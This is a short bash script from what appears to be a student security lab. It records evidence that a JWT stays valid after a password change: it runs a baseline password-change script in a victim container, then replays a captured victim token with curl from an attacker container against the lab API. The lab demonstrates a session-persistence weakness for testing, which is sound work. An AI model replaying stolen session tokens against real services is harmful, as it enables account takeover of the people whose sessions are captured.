#!/bin/bash
source /tmp/ev_header.sh
clear
H 'DATN LAB — B5a BASELINE SESSION PERSISTENCE'
echo 'Run: EVID-20261202 | victim 172.26.0.4'
echo
C 'change_password_baseline.sh (baseline)'
docker exec web-attk-identity-session-hijacking.victim.student bash -c 'cd /home/ubuntu && ./change_password_baseline.sh'
echo
C 'replay old JWT from attacker .3'
docker exec web-attk-identity-session-hijacking.attacker.student sh -c 'JWT=$(cat /tmp/live_victim.jwt); curl -s -o /dev/null -w "old token replay: HTTP %{http_code}\n" -H "Authorization: Bearer $JWT" http://172.26.0.2:8000/api/me'
echo
echo 'Expected: token cũ vẫn HTTP 200'
